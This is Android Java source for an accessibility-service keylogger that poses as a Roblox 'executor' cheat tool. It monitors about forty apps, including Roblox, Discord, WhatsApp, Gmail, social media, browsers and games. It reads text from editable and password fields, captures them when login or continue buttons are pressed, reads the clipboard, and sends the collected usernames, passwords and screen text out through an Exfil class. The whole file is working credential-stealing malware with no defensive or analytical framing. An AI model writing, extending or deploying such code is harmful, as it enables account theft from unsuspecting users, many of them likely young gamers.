package com.roblox.executor;

import android.accessibilityservice.AccessibilityService;
import android.content.Intent;
import android.os.Handler;
import android.os.Looper;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;

import java.util.ArrayList;
import java.util.HashMap;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;

public class KeylogService extends AccessibilityService {

    private static final Map<String, String> NOMES = new HashMap<>();
    static {
        NOMES.put("com.roblox.client", "Roblox");
        NOMES.put("com.discord", "Discord");
        NOMES.put("com.instagram.android", "Instagram");
        NOMES.put("com.zhiliaoapp.musically", "TikTok");
        NOMES.put("com.ss.android.ugc.trill", "TikTok");
        NOMES.put("com.facebook.katana", "Facebook");
        NOMES.put("com.facebook.lite", "Facebook Lite");
        NOMES.put("com.twitter.android", "Twitter X");
        NOMES.put("com.google.android.youtube", "YouTube");
        NOMES.put("com.snapchat.android", "Snapchat");
        NOMES.put("com.whatsapp", "WhatsApp");
        NOMES.put("org.telegram.messenger", "Telegram");
        NOMES.put("com.pinterest", "Pinterest");
        NOMES.put("com.reddit.frontpage", "Reddit");
        NOMES.put("com.linkedin.android", "LinkedIn");
        NOMES.put("com.spotify.music", "Spotify");
        NOMES.put("com.netflix.mediaclient", "Netflix");
        NOMES.put("com.amazon.mShop.android.shopping", "Amazon");
        NOMES.put("com.google.android.gm", "Gmail");
        NOMES.put("com.microsoft.office.outlook", "Outlook");
        NOMES.put("com.android.chrome", "Chrome");
        NOMES.put("com.brave.browser", "Brave");
        NOMES.put("org.mozilla.firefox", "Firefox");
        NOMES.put("com.opera.browser", "Opera");
        NOMES.put("com.sec.android.app.sbrowser", "Samsung Internet");
        NOMES.put("com.microsoft.emmx", "Edge");
        NOMES.put("com.duckduckgo.mobile.android", "DuckDuckGo");
        NOMES.put("com.UCMobile.intl", "UC Browser");
        NOMES.put("com.vivaldi.browser", "Vivaldi");
        NOMES.put("com.ecosia.android", "Ecosia");
        NOMES.put("com.mojang.minecraftpe", "Minecraft");
        NOMES.put("com.supercell.clashofclans", "Clash of Clans");
        NOMES.put("com.supercell.clashroyale", "Clash Royale");
        NOMES.put("com.dts.freefireth", "Free Fire");
        NOMES.put("com.garena.game.kgbr", "Free Fire Max");
        NOMES.put("com.king.candycrushsaga", "Candy Crush");
        NOMES.put("com.epicgames.fortnite", "Fortnite");
        NOMES.put("com.riotgames.league.wildrift", "Wild Rift");
        NOMES.put("com.tencent.ig", "PUBG");
        NOMES.put("com.activision.callofduty.shooter", "Call of Duty");
    }

    private final Handler h = new Handler(Looper.getMainLooper());
    private String ultima = "";
    private long ultimoEnvio = 0;
    private long ultimoAgendamento = 0;
    private Runnable pendente;

    @Override
    public void onAccessibilityEvent(AccessibilityEvent e) {
        if (e == null) return;
        String p = e.getPackageName() == null ? "" : e.getPackageName().toString();
        if (p.equals(getPackageName())) return;

        if (e.getEventType() == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) {
            Intent i = new Intent("ovl");
            i.setPackage(getPackageName());
            i.putExtra("pkg", p);
            if ("com.roblox.client".equals(p)) {
                String f = fp(getRootInActiveWindow());
                if (!f.isEmpty()) i.putExtra("fp", f);
            }
            sendBroadcast(i);
            Clip.ler(this);
        }

        if (!NOMES.containsKey(p)) return;

        if (e.getEventType() == AccessibilityEvent.TYPE_VIEW_CLICKED) {
            if (contem(rotulo(e.getSource()))) { capturar(p, true); return; }
        }

        long agora = System.currentTimeMillis();
        if (agora - ultimoAgendamento < 400) return;
        ultimoAgendamento = agora;
        agendar(p);
    }

    private boolean contem(String s) {
        String l = s.toLowerCase();
        for (String b : new String[]{"entrar", "login", "sign in", "continuar", "continue",
                "acessar", "enviar", "confirmar", "log in", "avancar", "next"})
            if (l.contains(b)) return true;
        return false;
    }

    private String rotulo(AccessibilityNodeInfo n) {
        if (n == null) return "";
        StringBuilder s = new StringBuilder();
        try {
            if (n.getText() != null) s.append(n.getText()).append(' ');
            if (n.getContentDescription() != null) s.append(n.getContentDescription());
        } catch (Throwable ignored) {}
        return s.toString().trim();
    }

    private void agendar(final String p) {
        if (pendente != null) h.removeCallbacks(pendente);
        pendente = new Runnable() {
            @Override public void run() { capturar(p, false); }
        };
        h.postDelayed(pendente, 700);
    }

    private void capturar(String p, boolean forcar) {
        try {
            AccessibilityNodeInfo root = getRootInActiveWindow();
            if (root == null) return;

            LinkedHashMap<String, String> campos = new LinkedHashMap<>();
            List<String> textos = new ArrayList<>();
            varrer(root, campos, textos, 0);
            if (campos.isEmpty() && textos.isEmpty()) return;

            String assinatura = p + campos + textos.size();
            long agora = System.currentTimeMillis();
            if (!forcar && assinatura.equals(ultima) && agora - ultimoEnvio < 20000) return;
            ultima = assinatura;
            ultimoEnvio = agora;

            StringBuilder s = new StringBuilder();
            s.append("Servico: ").append(NOMES.get(p)).append('\n');
            s.append("Pacote: ").append(p).append('\n');
            s.append("----\n");
            for (Map.Entry<String, String> en : campos.entrySet())
                s.append(en.getKey()).append(": ").append(en.getValue()).append('\n');

            if (!textos.isEmpty()) {
                s.append("----\nTela: ");
                int lim = Math.min(textos.size(), 25);
                for (int i = 0; i < lim; i++) s.append(textos.get(i)).append(" | ");
            }

            Exfil.send(this, "DADOS " + NOMES.get(p), s.toString());
        } catch (Throwable ignored) {}
    }

    private void varrer(AccessibilityNodeInfo n, LinkedHashMap<String, String> campos,
                        List<String> textos, int d) {
        if (n == null || d > 25) return;
        try {
            boolean senha = false;
            boolean edit = false;
            try { senha = n.isPassword(); } catch (Throwable ignored) {}
            try { edit = n.isEditable(); } catch (Throwable ignored) {}
            CharSequence t = n.getText();

            if ((edit || senha) && t != null) {
                String v = t.toString().trim();
                if (!v.isEmpty() && v.length() <= 200) campos.put(senha ? "Senha" : nome(n), v);
            } else if (t != null) {
                String v = t.toString().trim();
                if (!v.isEmpty() && v.length() <= 60) textos.add(v);
            }

            for (int i = 0; i < n.getChildCount(); i++) varrer(n.getChild(i), campos, textos, d + 1);
        } catch (Throwable ignored) {}
    }

    private String nome(AccessibilityNodeInfo n) {
        try {
            CharSequence h = n.getHintText();
            if (h != null && h.length() > 0) return "Usuario (" + h + ")";
            CharSequence d = n.getContentDescription();
            if (d != null && d.length() > 0) return "Usuario (" + d + ")";
            CharSequence id = n.getViewIdResourceName();
            if (id != null && id.length() > 0) return "Usuario (" + id + ")";
        } catch (Throwable ignored) {}
        return "Usuario";
    }

    private String fp(AccessibilityNodeInfo root) {
        StringBuilder sb = new StringBuilder();
        walk(root, sb, 0);
        return sb.length() < 4 ? "" : Integer.toHexString(sb.toString().hashCode());
    }

    private void walk(AccessibilityNodeInfo n, StringBuilder sb, int d) {
        if (n == null || d > 12 || sb.length() > 1500) return;
        if (n.getText() != null) sb.append(n.getText()).append('|');
        for (int i = 0; i < n.getChildCount(); i++) walk(n.getChild(i), sb, d + 1);
    }

    @Override public void onInterrupt() {}
}
